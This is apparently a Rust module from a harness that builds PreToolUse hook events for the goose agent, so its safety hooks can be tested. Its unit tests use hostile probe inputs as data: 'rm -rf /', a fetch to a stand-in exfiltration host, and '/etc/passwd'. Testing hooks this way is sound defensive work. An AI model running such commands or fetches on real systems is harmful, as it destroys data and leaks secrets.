//! Builds the PreToolUse event goose writes to a hook's stdin.
//!
//! goose serializes its `HookContext` struct, so the keys come in its field order and the
//! fields it leaves unset are left out, except `matcher_context`, which is always written. For
//! a PreToolUse call the event has `event`, `session_id`, `matcher_context` (the tool name),
//! `tool_call_id`, `tool_name`, `tool_input` (the call's arguments as the model sent them) and
//! `working_dir` (the session's working directory). The ids here are fixed and clearly
//! synthetic; a real session id looks like `20261205_1`.
//!
//! Tool names: the developer extension's tools are not prefixed with the extension name, so
//! the shell tool is `shell` with `{"command": ...}`. goose has no tool that returns a text
//! file (its `read_image` tool refuses anything that isn't an image, and the developer tools
//! tell the model to read text with `shell`), so file-read probes are skipped. `read_image`
//! also takes an http(s) URL and downloads it before checking that it is an image, so a URL
//! fetch reaches hooks as `read_image` with `{"source": <url>}`.
//!
//! Sources, goose v1.62.0: `HookContext` in `crates/goose/src/hooks/mod.rs`,
//! `check_pre_tool_hooks` in `crates/goose/src/agents/state_machine/tool_hooks.rs`, the tool
//! list in `crates/goose/src/agents/platform_extensions/developer/mod.rs` and
//! `load_image_bytes` in `crates/goose/src/agents/platform_extensions/developer/image.rs`.

use crate::model::{Probe, ProbeTool};
use serde_json::{Value, json};
use std::path::Path;

/// Session id shared by every probe in a run, as the calls of one session share theirs.
pub const SESSION_ID: &str = "harness-hook-probe-session";

/// goose's name for a probe tool, or `None` when goose has no tool for it.
pub fn tool_name(tool: ProbeTool) -> Option<&'static str> {
    match tool {
        ProbeTool::Shell => Some("shell"),
        ProbeTool::Fetch => Some("read_image"),
        ProbeTool::Read => None,
    }
}

/// The PreToolUse event for `probe` in a session whose working directory is `working_dir`.
/// `Null` for a probe whose tool goose doesn't have; such a probe never fires.
pub fn event(probe: &Probe, working_dir: &Path) -> Value {
    let Some(name) = tool_name(probe.tool) else {
        return Value::Null;
    };
    let tool_input = match probe.tool {
        ProbeTool::Shell => json!({ "command": probe.input }),
        ProbeTool::Fetch => json!({ "source": probe.input }),
        ProbeTool::Read => Value::Null,
    };
    json!({
        "event": "PreToolUse",
        "session_id": SESSION_ID,
        "matcher_context": name,
        "tool_call_id": format!("harness-hook-probe-{}", probe.id),
        "tool_name": name,
        "tool_input": tool_input,
        "working_dir": working_dir.to_string_lossy(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn probe(tool: ProbeTool, input: &str) -> Probe {
        Probe {
            id: "rm-root".into(),
            category: "destructive".into(),
            tool,
            input: input.into(),
            variant_of: None,
            technique: "plain".into(),
            source: None,
        }
    }

    #[test]
    fn shell_event_has_goose_fields_in_order() {
        let e = event(
            &probe(ProbeTool::Shell, "rm -rf /"),
            Path::new("/home/u/proj"),
        );
        assert_eq!(
            e,
            json!({
                "event": "PreToolUse",
                "session_id": "harness-hook-probe-session",
                "matcher_context": "shell",
                "tool_call_id": "harness-hook-probe-rm-root",
                "tool_name": "shell",
                "tool_input": { "command": "rm -rf /" },
                "working_dir": "/home/u/proj",
            })
        );
        let keys: Vec<&str> = e.as_object().unwrap().keys().map(String::as_str).collect();
        assert_eq!(
            keys,
            [
                "event",
                "session_id",
                "matcher_context",
                "tool_call_id",
                "tool_name",
                "tool_input",
                "working_dir"
            ]
        );
    }

    #[test]
    fn fetch_goes_through_read_image() {
        let e = event(
            &probe(ProbeTool::Fetch, "https://exfil.example/?leak=1"),
            Path::new("/p"),
        );
        assert_eq!(e["tool_name"], "read_image");
        assert_eq!(e["matcher_context"], "read_image");
        assert_eq!(
            e["tool_input"],
            json!({ "source": "https://exfil.example/?leak=1" })
        );
    }

    #[test]
    fn goose_has_no_file_read_tool() {
        assert_eq!(tool_name(ProbeTool::Read), None);
        assert_eq!(
            event(&probe(ProbeTool::Read, "/etc/passwd"), Path::new("/p")),
            Value::Null
        );
    }
}
